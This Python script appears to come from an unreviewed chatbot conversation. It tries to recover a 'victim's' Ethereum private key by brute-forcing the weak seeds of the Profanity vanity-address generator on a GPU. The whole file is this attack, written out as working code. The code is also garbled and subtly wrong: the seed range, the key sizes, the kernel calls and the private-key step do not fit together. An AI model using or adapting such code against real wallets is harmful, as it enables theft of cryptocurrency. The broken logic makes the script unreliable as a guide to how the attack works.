# Recovered from OpenAI ChatGPT export (2026-09-01) -- unreviewed chat code block
# Conversation: GPU-based Ethereum Address Generation
# Conversation ID: e23589c6-9730-4e30-bfc3-469359aae851
# Created: 2023-03-26T04:29:52.691043+00:00  Concepts: secp256k1 arithmetic
# Export path: scripts/0034--gpu-based-ethereum-address-generation--e23589c6-9730-4e30-bfc3-469359aae851/013.py  SHA256: fb24ccc94b9f1e40c9eb05e3ef38a5bb1682aa757d6c06f74f1e426fdcde6f77
import pyopencl as cl
import numpy as np
from hashlib import sha256
from binascii import unhexlify
from ecdsa import SECP256k1, SigningKey, VerifyingKey

# Parameters
N = 32 # number of public keys generated in each round
SEED_SIZE = 4 # bytes
PRIV_KEY_SIZE = 32 # bytes
PUB_KEY_SIZE = 32 # bytes
MSG = "Hello, world!".encode('utf-8')

# Load OpenCL kernel
with open('profanity.cl', 'r') as f:
    kernel_source = f.read()

# Initialize OpenCL context and command queue
ctx = cl.create_some_context()
queue = cl.CommandQueue(ctx)

# Compile kernel
prg = cl.Program(ctx, kernel_source).build()

# Generate victim's public key Qi,j
victim_private_key = sha256(MSG).digest()
victim_signing_key = SigningKey.from_string(victim_private_key, curve=SECP256k1)
victim_public_key = victim_signing_key.get_verifying_key().to_string()

# Precompute public keys
seeds = np.arange(2**SEED_SIZE, dtype=np.uint32)
public_keys = np.empty((seeds.size, PUB_KEY_SIZE), dtype=np.uint8)

# Create OpenCL buffers
seeds_buf = cl.Buffer(ctx, cl.mem_flags.READ_ONLY | cl.mem_flags.COPY_HOST_PTR, hostbuf=seeds)
public_keys_buf = cl.Buffer(ctx, cl.mem_flags.WRITE_ONLY, size=public_keys.nbytes)

# Execute kernel
global_size = (seeds.size,)
local_size = None
prg.generate_public_keys(queue, global_size, local_size, seeds_buf, public_keys_buf)
cl.enqueue_copy(queue, public_keys, public_keys_buf)

# Optimize public keys storage
public_keys = public_keys[:, -8:]

# Search for matching public key
found_seed = None
for i in range(0, public_keys.shape[0], N):
    # Generate N public keys in parallel
    public_keys_batch = prg.generate_public_keys(queue, (N,), None, victim_public_key.tobytes(), np.uint32(i), np.uint32(N), None)[0]
    public_keys_batch = np.frombuffer(public_keys_batch, dtype=np.uint8).reshape((N, PUB_KEY_SIZE))

    # Subtract (1<<192)G to get public keys in previous round
    prev_public_keys = prg.subtract_points(queue, (N,), None, public_keys_batch.tobytes(), None)[0]
    prev_public_keys = np.frombuffer(prev_public_keys, dtype=np.uint8).reshape((N, PUB_KEY_SIZE))

    # Check if any public key matches
    for j in range(N):
        if any((prev_public_keys[j] == public_keys).all(1)):
            found_seed = i + j
            break
    if found_seed is not None:
        break

# Compute private key from found seed
if found_seed is not None:
    private_key = sha256(np.uint32(found_seed).tobytes()).digest()
    signing_key = SigningKey.from_string(private_key, curve=SECP256k1)
    print("Private key found:", signing_key.to_string().hex())
else:
    print("Private key not found.")
